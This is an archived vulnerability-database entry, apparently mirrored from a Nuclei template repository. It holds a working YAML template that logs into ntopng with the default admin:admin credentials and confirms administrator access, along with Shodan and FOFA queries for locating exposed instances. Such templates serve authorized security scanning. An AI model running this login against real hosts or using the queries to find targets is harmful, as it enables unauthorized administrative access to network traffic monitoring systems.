---
title: 'ntopng-default-login: ntopng - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ntop
product: ntopng
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ntopng-default-login.yaml
biupoc_url: https://poc.biu.life/ti/r0Blxc1OQ9K71sRQJeppn1BHaWalsYz7fadv1PcypwMP9pcQcxdRT5YIMpykDMVRv8Q89628XYPPvQ
references:
- https://www.ntop.org/guides/ntopng/user_interface/index.html
- https://pentest-tools.com/vulnerabilities-exploits/ntopng-default-login_29055
- https://github.com/ntop/ntopng/issues/2450
- https://www.ntop.org/guides/ntopng/faq.html
- https://forum.netgate.com/topic/139045/cannot-login-to-ntopng
- https://github.com/ntop/ntopng/issues/9528
- https://forum.opnsense.org/index.php?topic=19749.0
- https://www.ntop.org/guides/ntopng/authentication.html
- https://blog.redbranch.net/2013/12/12/reset-ntopng-admin-password/
- https://techexpert.tips/ntopng/ntopng-password-recovery/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ntopng-default-login.yaml
---

# ntopng-default-login: ntopng - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r0Blxc1OQ9K71sRQJeppn1BHaWalsYz7fadv1PcypwMP9pcQcxdRT5YIMpykDMVRv8Q89628XYPPvQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ntopng
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

Detected the ntopng network traffic monitoring tool was found to be using default credentials (admin:admin). An attacker could have gained full administrative access to network traffic data, flow analysis, and system configuration.

## PoC

```yaml
id: ntopng-default-login

info:
  name: ntopng - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected the ntopng network traffic monitoring tool was found to be using default credentials (admin:admin). An attacker could have gained full administrative access to network traffic data, flow analysis, and system configuration.
  reference:
    - https://www.ntop.org/guides/ntopng/faq.html
    - https://www.ntop.org/guides/ntopng/api/rest/api_v2.html
  metadata:
    verified: true
    max-request: 3
    vendor: ntop
    product: ntopng
    shodan-query: 'http.title:"ntopng" port:3000'
    fofa-query: 'title="ntopng" && port="3000"'
  tags: ntopng,default-login,auth,vuln

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: ntopng_check
        part: header
        internal: true
        regex:
          - 'Location:.*login\.lua'

  - raw:
      - |
        POST /authorize.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&password={{password}}&referer=%2F

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 302'
          - '!contains(to_lower(header), "login.lua")'
        condition: and

  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    redirects: true
    max-redirects: 3
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "loggedUser = \"admin\"", "isAdministrator = true")'
        condition: and
# digest: 4b0a00483046022100f1f21efb132c8f53421f14998c11e5a415be7fbaf3d12c2aeb0caf814a63e77b02210080276cf0bc2f37d5b5dec1899d2d6676ea4d0ca36290ff5958adffb0c87c2b86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ntopng-default-login-ntopng-default-login.yaml`](../../pocs/2026/2026_ntopng-default-login-ntopng-default-login.yaml)


## 参考链接

- https://www.ntop.org/guides/ntopng/user_interface/index.html
- https://pentest-tools.com/vulnerabilities-exploits/ntopng-default-login_29055
- https://github.com/ntop/ntopng/issues/2450
- https://www.ntop.org/guides/ntopng/faq.html
- https://forum.netgate.com/topic/139045/cannot-login-to-ntopng
- https://github.com/ntop/ntopng/issues/9528
- https://forum.opnsense.org/index.php?topic=19749.0
- https://www.ntop.org/guides/ntopng/authentication.html
- https://blog.redbranch.net/2013/12/12/reset-ntopng-admin-password/
- https://techexpert.tips/ntopng/ntopng-password-recovery/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ntopng-default-login.yaml
